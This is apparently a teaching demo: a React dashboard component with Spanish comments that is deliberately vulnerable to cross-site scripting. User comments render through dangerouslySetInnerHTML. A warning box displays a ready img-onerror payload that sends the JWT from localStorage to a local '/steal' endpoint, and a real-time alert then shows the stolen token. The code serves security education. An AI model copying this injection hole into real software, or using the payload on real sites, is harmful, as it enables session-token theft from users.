import { useState, useEffect, useRef } from "react";
import { useNavigate } from "react-router-dom";
import "./App.css";

function Dashboard() {
  const [message, setMessage]       = useState("");
  const [comment, setComment]       = useState("");
  const [comments, setComments]     = useState([]);
  const [alert, setAlert]           = useState(null); // { token, at }
  const inputRef                    = useRef(null);
  const navigate                    = useNavigate();

  // Carga el mensaje protegido con JWT
  useEffect(() => {
    const token = localStorage.getItem("token");
    fetch("http://localhost:4000/dashboard", {
      headers: { Authorization: "Bearer " + token }
    })
      .then(res => res.json())
      .then(data => setMessage(data.message))
      .catch(() => navigate("/"));
  }, [navigate]);

  // SSE: escucha notificaciones de token robado en tiempo real
  useEffect(() => {
    const es = new EventSource("http://localhost:4000/events");
    es.onmessage = (e) => {
      const data = JSON.parse(e.data);
      setAlert(data);
    };
    return () => es.close();
  }, []);

  const addComment = () => {
    if (!comment.trim()) return;
    setComments(prev => [...prev, comment]); // ❌ VULNERABLE A XSS
    if (inputRef.current) inputRef.current.value = "";
    setComment("");
  };

  const handleLogout = () => {
    localStorage.removeItem("token");
    navigate("/");
  };

  return (
    <div className="dashboard-page">
      <header className="dashboard-header">
        <div className="logo">🔐 JWT Demo</div>
        <div className="user-info">
          <span>admin</span>
          <button className="logout-btn" onClick={handleLogout}>Cerrar sesión</button>
        </div>
      </header>

      <main className="dashboard-body">

        {/* Notificación de token robado */}
        {alert && (
          <div className="token-alert">
            <span className="alert-icon">🚨</span>
            <div className="alert-body">
              <div className="alert-title">TOKEN ROBADO VÍA XSS POR JORGE ADAN SORIA CHAVARIN >:D</div>
              <div className="alert-token">{alert.token}</div>
              <div className="alert-time">Recibido a las {alert.at}</div>
            </div>
            <button className="close-btn" onClick={() => setAlert(null)}>✕</button>
          </div>
        )}

        {/* Bienvenida */}
        <div className="card">
          <div className="card-header">
            <h3>Panel principal</h3>
            <span className="tag tag-info">Ruta protegida</span>
          </div>
          <p className="welcome-msg">
            {message
              ? <><span>{message}</span></>
              : "Cargando..."}
          </p>
        </div>

        {/* Demo XSS */}
        <div className="card">
          <div className="card-header">
            <h3>Sección de comentarios</h3>
            <span className="tag tag-danger">⚠ XSS Demo</span>
          </div>

          <div className="xss-warning">
            Esta sección es intencionalmente vulnerable. Prueba inyectar:<br />
            <code style={{ fontSize: "0.75rem" }}>
              {"<img src=x onerror=\"fetch('http://localhost:4000/steal?token='+localStorage.getItem('token'))\">"}
            </code>
          </div>

          <div className="comment-input-row">
            <input
              ref={inputRef}
              placeholder="Escribe un comentario (HTML permitido)..."
              onChange={e => setComment(e.target.value)}
              onKeyDown={e => e.key === "Enter" && addComment()}
            />
            <button onClick={addComment}>Agregar</button>
          </div>

          {comments.length > 0 && (
            <div className="comments-list">
              {comments.map((c, i) => (
                <div
                  key={i}
                  className="comment-item"
                  dangerouslySetInnerHTML={{ __html: c }}
                />
              ))}
            </div>
          )}
        </div>

      </main>
    </div>
  );
}

export default Dashboard;
